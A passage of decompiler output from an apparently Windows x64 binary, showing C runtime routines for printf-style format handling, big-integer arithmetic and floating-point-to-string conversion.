        if ((local_70 & 4) != 0) goto LAB_1400046e5;
LAB_1400048f9:
        local_a8[0] = (undefined1  [10])(float10)(double)pauVar16;
        FUN_140003c60(local_a8,&local_78);
        goto LAB_140004700;
      case 0x49:
        bVar12 = pbVar17[1];
        if (bVar12 == 0x36) {
          if (pbVar17[2] != 0x34) goto LAB_1400045ba;
          bVar12 = pbVar17[3];
          iVar21 = 3;
          param_4 = pbVar17 + 3;
          uVar9 = 4;
        }
        else if (bVar12 == 0x33) {
          if (pbVar17[2] != 0x32) goto LAB_1400045ba;
          bVar12 = pbVar17[3];
          iVar21 = 2;
          param_4 = pbVar17 + 3;
          uVar9 = 4;
        }
        else {
          iVar21 = 3;
          uVar9 = 4;
        }
        break;
      case 0x4c:
        bVar12 = pbVar17[1];
        local_70 = local_70 | 4;
        uVar9 = 4;
        break;
      case 0x53:
        goto LAB_140004a51;
      case 0x58:
      case 0x6f:
      case 0x75:
      case 0x78:
        local_70 = local_70 & 0xfffffeff;
        if (iVar21 == 3) {
          local_88[0] = *param_5;
        }
        else if (iVar21 == 2) {
          local_88[0] = (ulonglong)(uint)*param_5;
        }
        else {
          uVar9 = (uint)*param_5;
          local_88[0] = (ulonglong)(uVar9 & 0xffff);
          if (iVar21 != 1) {
            local_88[0] = (ulonglong)uVar9;
            if (iVar21 == 5) {
              local_88[0] = (ulonglong)(uVar9 & 0xff);
            }
          }
        }
        if (iVar10 == 0x75) {
          FUN_140003120(local_88[0],&local_78);
        }
        else {
          FUN_140002c00(iVar10,local_88[0],&local_78);
        }
        goto LAB_140004700;
      case 0x61:
        puVar15 = (ulonglong *)*param_5;
        uVar14 = local_70 | 0x20;
        uVar9 = local_70 & 4;
        local_70 = uVar14;
        if (uVar9 == 0) goto LAB_1400047d2;
LAB_1400045f9:
        local_c8 = *puVar15;
        uVar19 = (ushort)puVar15[1];
        uVar9 = (uint)(local_c8 >> 0x20) & 0x7fffffff | (uint)local_c8;
        if (0xfffe - ((-uVar9 | uVar9) >> 0x1f | (short)uVar19 * 2 & 0xffffU) >> 0x10 != 0)
        goto LAB_140004aaf;
        if ((short)uVar19 < 0) {
          local_70 = local_70 | 0x80;
        }
        uVar13 = uVar19 & 0x7fff;
        if (((uint)puVar15[1] & 0x7fff) == 0) {
          if (local_c8 != 0) {
            uVar13 = 0xc002;
          }
        }
        else {
          if ((uVar13 == 0x7fff) && (uVar9 == 0)) {
            FUN_140002b60((int)(short)uVar19 & 0x8000,0x14000940a,&local_78);
            goto LAB_140004700;
          }
          uVar13 = uVar13 + 0xc001;
        }
LAB_140004a3f:
        FUN_140003dc0(local_c8,uVar13,&local_78);
        goto LAB_140004700;
      case 99:
        auStack_68[0] = 0xffffffff;
        if (iVar21 - 2U < 2) {
LAB_140004873:
          auStack_68[0] = 0xffffffff;
          local_88[0] = CONCAT62(local_88[0]._2_6_,(short)*param_5);
          FUN_140002820((longlong)local_88,1,&local_78);
          param_5 = param_5 + 1;
        }
        else {
          local_88[0] = CONCAT71(local_88[0]._1_7_,(char)*param_5);
          FUN_1400029c0((char *)local_88,1,&local_78);
          param_5 = param_5 + 1;
        }
        goto LAB_140004346;
      case 100:
      case 0x69:
        local_70 = local_70 | 0x80;
        if (iVar21 == 3) {
          uVar11 = *param_5;
        }
        else {
          uVar3 = *param_5;
          uVar11 = (longlong)(int)(uint)uVar3;
          if (iVar21 != 2) {
            if (iVar21 == 1) {
              uVar11 = (ulonglong)(short)uVar3;
            }
            else if (iVar21 == 5) {
              uVar11 = (longlong)(char)uVar3;
            }
          }
        }
        FUN_140003120(uVar11,&local_78);
        param_5 = param_5 + 1;
        goto LAB_140004346;
      case 0x65:
        pauVar16 = (undefined1 (*) [10])*param_5;
        uVar14 = local_70 | 0x20;
        uVar9 = local_70 & 4;
        local_70 = uVar14;
        if (uVar9 == 0) goto LAB_1400048a5;
LAB_140004748:
        local_a8[0] = *pauVar16;
        FUN_140003ae0(local_a8,&local_78);
        goto LAB_140004700;
      case 0x66:
        pauVar16 = (undefined1 (*) [10])*param_5;
        uVar14 = local_70 | 0x20;
        uVar9 = local_70 & 4;
        local_70 = uVar14;
        if (uVar9 == 0) goto LAB_1400048cf;
LAB_140004720:
        local_a8[0] = *pauVar16;
        FUN_140003b80(local_a8,&local_78);
        goto LAB_140004700;
      case 0x67:
        pauVar16 = (undefined1 (*) [10])*param_5;
        uVar14 = local_70 | 0x20;
        uVar9 = local_70 & 4;
        local_70 = uVar14;
        if (uVar9 == 0) goto LAB_1400048f9;
LAB_1400046e5:
        local_a8[0] = *pauVar16;
        FUN_140003c60(local_a8,&local_78);
        goto LAB_140004700;
      case 0x68:
        bVar12 = pbVar17[1];
        if (bVar12 == 0x68) {
          bVar12 = pbVar17[2];
          iVar21 = 5;
          param_4 = pbVar17 + 2;
          uVar9 = 4;
        }
        else {
          iVar21 = 1;
          uVar9 = 4;
        }
        break;
      case 0x6a:
      case 0x74:
      case 0x7a:
        bVar12 = pbVar17[1];
        iVar21 = 3;
        uVar9 = 4;
        break;
      case 0x6c:
        bVar12 = pbVar17[1];
        if (bVar12 == 0x6c) {
          bVar12 = pbVar17[2];
          iVar21 = 3;
          param_4 = pbVar17 + 2;
          uVar9 = 4;
        }
        else {
          iVar21 = 2;
          uVar9 = 4;
        }
        break;
      case 0x6d:
        pcVar5 = strerror(iVar1);
        FUN_140002b10(pcVar5,&local_78);
        goto LAB_140004346;
      case 0x6e:
        plVar2 = (longlong *)*param_5;
        if (iVar21 == 5) {
          *(char *)plVar2 = (char)local_54;
        }
        else if (iVar21 == 1) {
          *(short *)plVar2 = (short)local_54;
        }
        else if ((iVar21 == 2) || (iVar21 != 3)) {
          *(int *)plVar2 = local_54;
        }
        else {
          *plVar2 = (longlong)local_54;
        }
LAB_140004700:
        param_5 = param_5 + 1;
        goto LAB_140004346;
      case 0x70:
        if ((uVar9 == 0) && (local_70 == uVar18)) {
          auStack_68[0] = 0x10;
          local_70 = uVar18 | 0x200;
        }
        FUN_140002c00(0x78,*param_5,&local_78);
        param_5 = param_5 + 1;
        goto LAB_140004346;
      case 0x73:
        if (iVar21 - 2U < 2) {
LAB_140004a51:
          _Str = (wchar_t *)*param_5;
          if (_Str == (wchar_t *)0x0) {
            _Str = L"(null)";
          }
          if ((int)auStack_68[0] < 0) {
            sVar8 = wcslen(_Str);
            FUN_140002820((longlong)_Str,(int)sVar8,&local_78);
          }
          else {
            FUN_140007380((longlong)_Str,(longlong)(int)auStack_68[0]);
            FUN_140002820((longlong)_Str,extraout_EAX,&local_78);
          }
          param_5 = param_5 + 1;
        }
        else {
          FUN_140002b10((char *)*param_5,&local_78);
          param_5 = param_5 + 1;
        }
        goto LAB_140004346;
      }
      pbVar17 = param_4;
      if (bVar12 == 0) {
        return local_54;
      }
    } while( true );
  }
  if (((local_70 & 0x4000) != 0) || (local_54 < local_50)) {
    if ((local_70 & 0x2000) == 0) {
      *(char *)((longlong)&local_78->_ptr + (longlong)local_54) = (char)uVar14;
    }
    else {
      fputc(uVar9,local_78);
    }
  }
  local_54 = iVar21 + 1;
  param_4 = pbVar22;
  goto LAB_140004346;
switchD_14000439a_caseD_25:
  FUN_1400027c0(0x25,&local_78);
LAB_140004346:
  uVar14 = (uint)*param_4;
  uVar9 = (uint)(char)*param_4;
  if (uVar9 == 0) {
    return local_54;
  }
  goto LAB_140004359;
}




int * FUN_140004c90(int param_1)

{
  int iVar1;
  int *piVar2;
  int iVar3;
  
  iVar3 = 0;
  if (0x1b < param_1) {
    iVar1 = 4;
    do {
      iVar1 = iVar1 * 2;
      iVar3 = iVar3 + 1;
    } while (iVar1 + 0x17 < param_1);
  }
  piVar2 = (int *)FUN_1400067b0(iVar3);
  *piVar2 = iVar3;
  return piVar2 + 1;
}




int * FUN_140004cd0(char *param_1,undefined8 *param_2,int param_3)

{
  char cVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  int iVar5;
  
  if (param_3 < 0x1c) {
    iVar5 = 0;
  }
  else {
    iVar2 = 4;
    iVar5 = 0;
    do {
      iVar2 = iVar2 * 2;
      iVar5 = iVar5 + 1;
    } while (iVar2 + 0x17 < param_3);
  }
  piVar3 = (int *)FUN_1400067b0(iVar5);
  *piVar3 = iVar5;
  cVar1 = *param_1;
  *(char *)(piVar3 + 1) = cVar1;
  piVar4 = piVar3 + 1;
  while (cVar1 != '\0') {
    param_1 = param_1 + 1;
    cVar1 = *param_1;
    piVar4 = (int *)((longlong)piVar4 + 1);
    *(char *)piVar4 = cVar1;
  }
  if (param_2 != (undefined8 *)0x0) {
    *param_2 = piVar4;
  }
  return piVar3 + 1;
}




void FUN_140004d50(longlong param_1)

{
  *(ulonglong *)(param_1 + 4) =
       CONCAT44(1 << ((byte)*(undefined4 *)(param_1 + -4) & 0x1f),*(undefined4 *)(param_1 + -4));
  FUN_1400068b0((undefined8 *)(param_1 + -4));
  return;
}




int FUN_140004d80(longlong param_1,longlong param_2)

{
  uint *puVar1;
  uint *puVar2;
  uint uVar3;
  ulonglong uVar4;
  longlong lVar5;
  uint *puVar6;
  ulonglong uVar7;
  uint *puVar8;
  ulonglong uVar9;
  int iVar10;
  uint *puVar11;
  uint *puVar12;
  ulonglong uVar13;
  int local_4c;
  
  if (*(int *)(param_1 + 0x14) < *(int *)(param_2 + 0x14)) {
    return 0;
  }
  iVar10 = *(int *)(param_2 + 0x14) + -1;
  puVar6 = (uint *)(param_2 + 0x18);
  puVar1 = (uint *)(param_1 + 0x18);
  puVar2 = puVar6 + iVar10;
  puVar8 = puVar1 + iVar10;
  uVar9 = (ulonglong)*puVar8 / (ulonglong)(*puVar2 + 1);
  local_4c = (int)uVar9;
  if (*puVar2 + 1 <= *puVar8) {
    uVar13 = 0;
    uVar7 = 0;
    puVar11 = puVar1;
    puVar12 = puVar6;
    do {
      uVar3 = *puVar12;
      puVar12 = puVar12 + 1;
      uVar4 = uVar3 * uVar9 + uVar13;
      uVar13 = uVar4 >> 0x20;
      lVar5 = ((ulonglong)*puVar11 - (uVar4 & 0xffffffff)) - uVar7;
      *puVar11 = (uint)lVar5;
      uVar7 = (ulonglong)((uint)((ulonglong)lVar5 >> 0x20) & 1);
      puVar11 = puVar11 + 1;
    } while (puVar12 <= puVar2);
    if (*puVar8 == 0) {
      while ((puVar8 = puVar8 + -1, puVar1 < puVar8 && (*puVar8 == 0))) {
        iVar10 = iVar10 + -1;
      }
      *(int *)(param_1 + 0x14) = iVar10;
      uVar3 = FUN_140006ed0(param_1,param_2);
      goto joined_r0x000140004e43;
    }
  }
  uVar3 = FUN_140006ed0(param_1,param_2);
joined_r0x000140004e43:
  if (-1 < (int)uVar3) {
    uVar9 = 0;
    puVar8 = puVar1;
    do {
      uVar3 = *puVar6;
      puVar6 = puVar6 + 1;
      lVar5 = ((ulonglong)*puVar8 - (ulonglong)uVar3) - uVar9;
      *puVar8 = (uint)lVar5;
      uVar9 = (ulonglong)((uint)((ulonglong)lVar5 >> 0x20) & 1);
      puVar8 = puVar8 + 1;
    } while (puVar6 <= puVar2);
    puVar6 = puVar1 + iVar10;
    if (*puVar6 == 0) {
      while ((puVar6 = puVar6 + -1, puVar1 < puVar6 && (*puVar6 == 0))) {
        iVar10 = iVar10 + -1;
      }
      *(int *)(param_1 + 0x14) = iVar10;
      local_4c = local_4c + 1;
    }
    else {
      local_4c = local_4c + 1;
    }
  }
  return local_4c;
}




/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

int * FUN_140004f00(int *param_1,int param_2,uint *param_3,uint *param_4,uint param_5,uint param_6,
                   uint *param_7,undefined8 *param_8)

{
  uint uVar1;
  bool bVar2;
  bool bVar3;
  bool bVar4;
  bool bVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  undefined8 *puVar10;
  uint *puVar11;
  longlong lVar12;
  int *piVar13;
  undefined8 *puVar14;
  undefined8 *puVar15;
  undefined8 *puVar16;
  undefined8 *puVar17;
  byte bVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  char *pcVar23;
  int iVar24;
  uint uVar25;
  uint uVar26;
  uint *puVar27;
  byte *pbVar28;
  byte *pbVar29;
  int iVar30;
  uint uVar31;
  longlong lVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  ulonglong uVar36;
  byte *pbVar37;
  double dVar38;
  double dVar39;
  double dVar40;
  double dVar41;
  double dVar42;
  uint local_d8;
  uint local_bc;
  byte *local_a8;
  uint local_80;
  uint local_7c;
  uint local_4c [3];
  
  uVar35 = *param_4;
  local_7c = param_6;
  *param_4 = uVar35 & 0xffffffcf;
  uVar6 = uVar35 & 7;
  if (uVar6 == 3) {
    iVar7 = 8;
    pcVar23 = "Infinity";
    *param_7 = 0xffff8000;
  }
  else {
    uVar8 = uVar35 & 4;
    if ((uVar35 & 4) == 0) {
      if (uVar6 != 0) {
        iVar7 = *param_1;
        iVar24 = 0x20;
        iVar19 = 0;
        if (0x20 < iVar7) {
          do {
            iVar24 = iVar24 * 2;
            iVar19 = iVar19 + 1;
          } while (iVar24 < iVar7);
        }
        puVar10 = (undefined8 *)FUN_1400067b0(iVar19);
        lVar32 = (longlong)(iVar7 + -1 >> 5);
        puVar11 = param_3;
        puVar27 = (uint *)(puVar10 + 3);
        do {
          uVar6 = *puVar11;
          puVar11 = puVar11 + 1;
          *puVar27 = uVar6;
          puVar27 = puVar27 + 1;
        } while (puVar11 <= param_3 + lVar32);
        lVar12 = lVar32 * 4 + 4;
        if ((longlong)(param_3 + lVar32) + 1U < (longlong)param_3 + 1U) {
          lVar12 = 4;
        }
        lVar32 = lVar12 + (longlong)puVar10;
        uVar36 = lVar12 >> 2;
LAB_14000500d:
        iVar24 = (int)uVar36;
        uVar6 = iVar24 - 1;
        uVar36 = (ulonglong)uVar6;
        if (*(int *)(lVar32 + 0x14) == 0) goto LAB_140005000;
        *(int *)((longlong)puVar10 + 0x14) = iVar24;
        puVar11 = (uint *)((longlong)puVar10 + (longlong)(int)uVar6 * 4 + 0x18);
        uVar6 = 0x1f;
        if (*puVar11 != 0) {
          for (; *puVar11 >> uVar6 == 0; uVar6 = uVar6 - 1) {
          }
        }
        iVar24 = iVar24 * 0x20 - (uVar6 ^ 0x1f);
        goto LAB_140005034;
      }
      goto LAB_1400051e8;
    }
    if (uVar6 != 4) {
      return (int *)0x0;
    }
    iVar7 = 3;
    pcVar23 = "NaN";
    *param_7 = 0xffff8000;
  }
  piVar13 = FUN_140004cd0(pcVar23,param_8,iVar7);
  return piVar13;
LAB_140005000:
  lVar32 = lVar32 + -4;
  if (uVar6 == 0) goto LAB_140005250;
  goto LAB_14000500d;
code_r0x000140005501:
  bVar18 = (char)uVar22 + 1;
LAB_140005508:
  *pbVar28 = bVar18;
  local_7c = uVar31 + 1;
  uVar8 = 0x20;
  pbVar29 = local_a8;
  local_a8 = pbVar37;
  goto LAB_1400056d6;
code_r0x000140005a4f:
  puVar10 = FUN_140006920(puVar10,10,0);
  if (puVar15 == puVar14) {
    puVar15 = FUN_140006920(puVar15,10,0);
    puVar14 = puVar15;
  }
  else {
    puVar15 = FUN_140006920(puVar15,10,0);
    puVar14 = FUN_140006920(puVar14,10,0);
  }
  local_4c[0] = local_4c[0] + 1;
  pbVar28 = pbVar37;
  goto LAB_140005a9a;
LAB_140005250:
  *(undefined4 *)((longlong)puVar10 + 0x14) = 0;
  iVar24 = 0;
LAB_140005034:
  local_4c[0] = FUN_140006630((longlong)puVar10);
  iVar19 = param_2;
  if (local_4c[0] != 0) {
    FUN_140006520((longlong)puVar10,local_4c[0]);
    iVar19 = param_2 + local_4c[0];
    iVar24 = iVar24 - local_4c[0];
  }
  if (*(int *)((longlong)puVar10 + 0x14) == 0) {
    FUN_1400068b0(puVar10);
LAB_1400051e8:
    *param_7 = 1;
    piVar13 = FUN_140004cd0("0",param_8,1);
    return piVar13;
  }
  uVar36 = FUN_1400070f0((longlong)puVar10,(int *)local_4c);
  iVar30 = iVar19 + iVar24;
  iVar20 = iVar30 + -1;
  uVar6 = (uint)(uVar36 >> 0x20) & 0xfffff | 0x3ff00000;
  iVar21 = 1 - iVar30;
  if (-1 < iVar20) {
    iVar21 = iVar20;
  }
  dVar38 = ((double)(uVar36 & 0xffffffff | (ulonglong)uVar6 << 0x20) - _DAT_140009590) *
           _DAT_140009598 + _DAT_1400095a0 + (double)iVar20 * _DAT_1400095a8;
  if (0 < iVar21 + -0x435) {
    dVar38 = dVar38 + (double)(iVar21 + -0x435) * _DAT_1400095b0;
  }
  uVar33 = (uint)dVar38;
  if ((dVar38 < 0.0) && ((double)(int)uVar33 != dVar38)) {
    uVar33 = uVar33 - 1;
  }
  dVar38 = (double)(uVar36 & 0xffffffff | (ulonglong)(uVar6 + iVar20 * 0x100000) << 0x20);
  iVar20 = iVar24 - iVar20;
  uVar6 = iVar20 - 1;
  if (uVar33 < 0x17) {
    if (dVar38 < *(double *)(PTR_DAT_140009890 + (longlong)(int)uVar33 * 8)) {
      bVar4 = false;
      uVar33 = uVar33 - 1;
      goto LAB_140005287;
    }
    bVar4 = false;
    uVar25 = 0;
    if (iVar20 < 1) {
      uVar6 = 0;
      uVar25 = 1 - iVar20;
    }
LAB_140005188:
    uVar6 = uVar6 + uVar33;
    local_bc = 0;
    uVar34 = uVar33;
  }
  else {
    bVar4 = true;
LAB_140005287:
    uVar25 = 0;
    if ((int)uVar6 < 0) {
      uVar6 = 0;
      uVar25 = 1 - iVar20;
    }
    if (-1 < (int)uVar33) goto LAB_140005188;
    uVar25 = uVar25 - uVar33;
    local_bc = -uVar33;
    uVar34 = 0;
  }
  uVar26 = local_bc;
  uVar9 = uVar25;
  if (param_5 < 10) {
    if ((int)param_5 < 6) {
      bVar2 = iVar30 + 0x3fdU < 0x7f8;
      if (param_5 == 4) goto LAB_140005944;
      if (param_5 == 5) goto LAB_140005d5f;
      bVar5 = false;
      if (param_5 == 2) goto LAB_14000594b;
      if (param_5 == 3) goto LAB_140005320;
      goto LAB_140005540;
    }
    bVar2 = false;
    param_5 = param_5 - 4;
    if (param_5 == 4) {
LAB_140005944:
      bVar5 = true;
LAB_14000594b:
      local_4c[0] = 1;
      if (0 < (int)param_6) {
        local_4c[0] = param_6;
      }
      local_d8 = local_4c[0];
      local_7c = local_4c[0];
      uVar1 = local_4c[0];
    }
    else {
      if (param_5 == 5) {
LAB_140005d5f:
        bVar5 = true;
      }
      else {
        bVar5 = false;
        if (param_5 == 2) goto LAB_14000594b;
        param_5 = 3;
      }
LAB_140005320:
      uVar1 = uVar33 + param_6 + 1;
      local_4c[0] = 1;
      if (0 < (int)uVar1) {
        local_4c[0] = uVar1;
      }
      local_d8 = uVar33 + param_6;
    }
    local_a8 = (byte *)FUN_140004c90(local_4c[0]);
    local_80 = param_1[3] - 1;
    if (local_80 != 0) goto LAB_14000536f;
LAB_140005394:
    dVar41 = DAT_1400095c8;
    bVar2 = (bool)(bVar2 & uVar1 < 0xf);
    if ((bVar2) && (!(uVar33 != 0 || local_80 != 0))) {
      local_4c[0] = 0;
      if ((bVar4) && (dVar38 < DAT_1400095c0)) {
        if (uVar1 == 0) {
          dVar41 = dVar38 + dVar38 + _DAT_1400095d8;
          dVar40 = (double)((ulonglong)dVar41 & 0xffffffff |
                           (ulonglong)((int)((ulonglong)dVar41 >> 0x20) + 0xfcc00000) << 0x20);
          goto LAB_14000572f;
        }
        if (0 < (int)local_d8) {
          dVar39 = dVar38 * DAT_1400095c8;
          uVar31 = 0xffffffff;
          dVar40 = DAT_1400095d0 * dVar39 + _DAT_1400095d8;
          dVar40 = (double)((ulonglong)dVar40 & 0xffffffff |
                           (ulonglong)((int)((ulonglong)dVar40 >> 0x20) + 0xfcc00000) << 0x20);
          uVar35 = local_d8;
          goto LAB_14000541e;
        }
LAB_140005758:
        local_80 = 0;
        goto LAB_140005760;
      }
      dVar40 = dVar38 + dVar38 + _DAT_1400095d8;
      dVar40 = (double)((ulonglong)dVar40 & 0xffffffff |
                       (ulonglong)((int)((ulonglong)dVar40 >> 0x20) + 0xfcc00000) << 0x20);
      if (uVar1 != 0) {
        uVar31 = 0;
        uVar35 = uVar1;
        dVar39 = dVar38;
LAB_14000541e:
        if (bVar5) {
          pbVar28 = local_a8 + 1;
          dVar40 = DAT_140009600 / *(double *)(PTR_DAT_140009890 + (longlong)(int)(uVar35 - 1) * 8)
                   - dVar40;
          *local_a8 = (char)(int)dVar39 + 0x30;
          dVar42 = DAT_1400095c8;
          dVar41 = DAT_1400095c0;
          dVar39 = dVar39 - (double)(int)dVar39;
          pbVar37 = pbVar28;
          if (dVar40 <= dVar39) {
            do {
              if (dVar41 - dVar39 < dVar40) {
                uVar22 = (uint)pbVar37[-1];
                goto LAB_1400054f8;
              }
              local_4c[0] = local_4c[0] + 1;
              if ((int)uVar35 <= (int)local_4c[0]) goto LAB_140005758;
              dVar39 = dVar39 * dVar42;
              pbVar28 = pbVar37 + 1;
              dVar40 = dVar40 * dVar42;
              iVar21 = (int)dVar39;
              *pbVar37 = (char)iVar21 + 0x30;
              dVar39 = dVar39 - (double)iVar21;
              pbVar37 = pbVar28;
            } while (dVar40 <= dVar39);
          }
          uVar8 = (uint)NAN(dVar39);
          if (dVar39 != 0.0) {
            uVar8 = 1;
          }
          uVar8 = uVar8 << 4;
          local_7c = uVar31 + 1;
          pbVar29 = local_a8;
          local_a8 = pbVar28;
          goto LAB_1400056d6;
        }
        dVar40 = dVar40 * *(double *)(PTR_DAT_140009890 + (longlong)(int)(uVar35 - 1) * 8);
        local_4c[0] = 1;
        pbVar28 = local_a8;
        dVar42 = dVar39;
        bVar5 = false;
        while( true ) {
          iVar7 = (int)dVar42;
          if (iVar7 != 0) {
            dVar42 = dVar42 - (double)iVar7;
            bVar5 = bVar2;
          }
          pbVar37 = pbVar28 + 1;
          uVar22 = iVar7 + 0x30;
          *pbVar28 = (byte)uVar22;
          if (local_4c[0] == uVar35) break;
          dVar42 = dVar42 * dVar41;
          local_4c[0] = local_4c[0] + 1;
          pbVar28 = pbVar37;
          bVar5 = bVar2;
        }
        if (!bVar5) {
          dVar42 = dVar39;
        }
        if (dVar40 + DAT_140009600 < dVar42) {
LAB_1400054f8:
          do {
            pbVar28 = pbVar37 + -1;
            if ((char)uVar22 != '9') goto code_r0x000140005501;
            if (pbVar28 == local_a8) {
              uVar31 = uVar31 + 1;
              bVar18 = 0x31;
              goto LAB_140005508;
            }
            uVar22 = (uint)pbVar37[-2];
            pbVar37 = pbVar28;
          } while( true );
        }
        if (dVar42 < DAT_140009600 - dVar40) {
          uVar8 = (uint)NAN(dVar42);
          if (dVar42 != 0.0) {
            uVar8 = 1;
          }
          uVar8 = uVar8 << 4;
LAB_140006330:
          do {
            pbVar28 = pbVar37;
            pbVar37 = pbVar28 + -1;
          } while (pbVar28[-1] == 0x30);
          local_7c = uVar31 + 1;
          pbVar29 = local_a8;
          local_a8 = pbVar28;
          goto LAB_1400056d6;
        }
        if ((-1 < iVar19) && (-1 < param_1[5])) {
          local_80 = 0;
          dVar41 = *(double *)PTR_DAT_140009890;
          goto LAB_140005e2c;
        }
        local_80 = 0;
        puVar14 = (undefined8 *)0x0;
        bVar2 = false;
        goto LAB_1400057fe;
      }
LAB_14000572f:
      if (dVar40 < dVar38 - _DAT_1400095e0) {
        local_7c = 2;
        puVar16 = (undefined8 *)0x0;
        puVar14 = (undefined8 *)0x0;
        goto LAB_1400056b2;
      }
      if ((double)((ulonglong)dVar40 ^ _DAT_1400095f0) <= dVar38 - _DAT_1400095e0)
      goto LAB_140005758;
LAB_14000596b:
      puVar16 = (undefined8 *)0x0;
      puVar14 = (undefined8 *)0x0;
LAB_140005970:
      uVar8 = 0x10;
      local_7c = -local_7c;
      pbVar29 = local_a8;
      goto LAB_1400056c1;
    }
LAB_140005760:
    if (-1 < iVar19) goto LAB_140005650;
LAB_14000576b:
    if (bVar5) {
LAB_140005776:
      local_4c[0] = (iVar7 - iVar24) + 1;
      if (iVar19 - (iVar7 - iVar24) < param_1[1]) {
        if ((param_5 - 3 & 0xfffffffd) == 0) goto LAB_140005d2a;
        local_4c[0] = (iVar19 - param_1[1]) + 1;
        if (((int)param_5 < 2 || (int)uVar1 < 1) || ((int)local_4c[0] <= (int)uVar1))
        goto LAB_1400057c8;
        if ((int)(uVar1 - 1) <= (int)local_bc) {
          uVar26 = local_bc - (uVar1 - 1);
          uVar6 = uVar6 + uVar1;
          local_4c[0] = uVar1;
          uVar9 = uVar25 + uVar1;
          goto LAB_1400057da;
        }
LAB_140005f49:
        uVar26 = 0;
        uVar6 = uVar6 + uVar1;
        uVar34 = uVar34 + ((uVar1 - 1) - local_bc);
        local_bc = uVar1 - 1;
        local_4c[0] = uVar1;
        uVar9 = uVar1 + uVar25;
      }
      else if ((int)param_5 < 2) {
LAB_1400057c8:
        uVar6 = uVar6 + local_4c[0];
        uVar9 = local_4c[0] + uVar25;
      }
      else {
LAB_140005d2a:
        if ((int)local_bc < (int)(uVar1 - 1)) goto LAB_140005f49;
        uVar26 = local_bc - (uVar1 - 1);
        if ((int)uVar1 < 0) {
          local_4c[0] = 0;
          uVar25 = uVar25 - uVar1;
        }
        else {
          uVar6 = uVar6 + uVar1;
          uVar9 = uVar1 + uVar25;
          local_4c[0] = uVar1;
        }
      }
LAB_1400057da:
      puVar14 = (undefined8 *)FUN_1400069e0(1);
      bVar2 = true;
    }
    else {
      puVar14 = (undefined8 *)0x0;
      bVar2 = false;
    }
LAB_1400057fe:
    if ((0 < (int)uVar25) && (0 < (int)uVar6)) {
      local_4c[0] = uVar6;
      if ((int)uVar25 <= (int)uVar6) {
        local_4c[0] = uVar25;
      }
      uVar9 = uVar9 - local_4c[0];
      uVar6 = uVar6 - local_4c[0];
      uVar25 = uVar25 - local_4c[0];
    }
    puVar15 = puVar10;
    if (local_bc != 0) {
      if ((bVar2) && (uVar26 != 0)) {
        puVar14 = FUN_140006c10(puVar14,uVar26);
        puVar15 = (undefined8 *)FUN_140006aa0((longlong)puVar14,(longlong)puVar10);
        FUN_1400068b0(puVar10);
        local_bc = local_bc - uVar26;
        if (local_bc == 0) goto LAB_140005852;
      }
      puVar15 = FUN_140006c10(puVar15,local_bc);
    }
LAB_140005852:
    puVar16 = (undefined8 *)FUN_1400069e0(1);
    if (uVar34 == 0) {
      bVar5 = false;
      if ((((int)param_5 < 2) && (iVar24 == 1)) && (param_1[1] + 1 < param_2)) {
        uVar9 = uVar9 + 1;
        bVar5 = true;
        uVar6 = uVar6 + 1;
      }
      uVar35 = 0x1f;
    }
    else {
      puVar16 = FUN_140006c10(puVar16,uVar34);
      if ((((int)param_5 < 2) && (iVar24 == 1)) && (param_1[1] + 1 < param_2)) {
        uVar9 = uVar9 + 1;
        bVar5 = true;
        uVar6 = uVar6 + 1;
      }
      else {
        bVar5 = false;
      }
      puVar11 = (uint *)((longlong)puVar16 +
                        (longlong)(*(int *)((longlong)puVar16 + 0x14) + -1) * 4 + 0x18);
      uVar35 = 0x1f;
      if (*puVar11 != 0) {
        for (; *puVar11 >> uVar35 == 0; uVar35 = uVar35 - 1) {
        }
      }
      uVar35 = uVar35 ^ 0x1f;
    }
    uVar35 = (uVar35 - uVar6) - 4 & 0x1f;
    puVar10 = puVar15;
    local_4c[0] = uVar35;
    if (0 < (int)(uVar9 + uVar35)) {
      puVar10 = (undefined8 *)FUN_140006da0(puVar15,uVar9 + uVar35);
    }
    if (0 < (int)(uVar6 + local_4c[0])) {
      puVar16 = (undefined8 *)FUN_140006da0(puVar16,uVar6 + local_4c[0]);
    }
    bVar3 = 2 < (int)param_5;
    if ((bVar4) && (uVar6 = FUN_140006ed0((longlong)puVar10,(longlong)puVar16), (int)uVar6 < 0)) {
      uVar6 = uVar33 - 1;
      puVar10 = FUN_140006920(puVar10,10,0);
      if (bVar2) {
        puVar14 = FUN_140006920(puVar14,10,0);
        if (!bVar3 || 0 < (int)local_d8) {
          local_7c = uVar33;
          goto LAB_1400059b4;
        }
      }
      else if (!bVar3 || 0 < (int)local_d8) {
        local_7c = uVar33;
        goto LAB_140005c10;
      }
LAB_140005904:
      if (local_d8 == 0) {
        puVar16 = FUN_140006920(puVar16,5,0);
        uVar35 = FUN_140006ed0((longlong)puVar10,(longlong)puVar16);
        if (0 < (int)uVar35) {
          local_7c = uVar6 + 2;
          goto LAB_1400056b2;
        }
      }
      goto LAB_140005970;
    }
    local_d8 = uVar1;
    if (((int)uVar1 < 1) && (uVar6 = uVar33, bVar3)) goto LAB_140005904;
    local_7c = uVar33 + 1;
    if (bVar2) {
LAB_1400059b4:
      puVar15 = puVar14;
      if (0 < (int)(uVar35 + uVar25)) {
        puVar15 = (undefined8 *)FUN_140006da0(puVar14,uVar35 + uVar25);
      }
      puVar14 = puVar15;
      if (bVar5) {
        puVar14 = (undefined8 *)FUN_1400067b0(*(int *)(puVar15 + 1));
        memcpy(puVar14 + 2,puVar15 + 2,(longlong)*(int *)((longlong)puVar15 + 0x14) * 4 + 8);
        puVar14 = (undefined8 *)FUN_140006da0(puVar14,1);
      }
      local_4c[0] = 1;
      pbVar28 = local_a8;
LAB_140005a9a:
      iVar7 = FUN_140004d80((longlong)puVar10,(longlong)puVar16);
      uVar35 = iVar7 + 0x30;
      uVar6 = FUN_140006ed0((longlong)puVar10,(longlong)puVar15);
      puVar17 = (undefined8 *)FUN_140006f20((longlong)puVar16,(longlong)puVar14);
      bVar18 = (byte)uVar35;
      if (*(int *)(puVar17 + 2) == 0) {
        uVar33 = FUN_140006ed0((longlong)puVar10,(longlong)puVar17);
        FUN_1400068b0(puVar17);
        if ((uVar33 == 0 && param_5 == 0) && (uVar33 = 0, (*param_3 & 1) == 0 && local_80 == 0)) {
          if (uVar35 == 0x39) {
            pbVar37 = pbVar28 + 1;
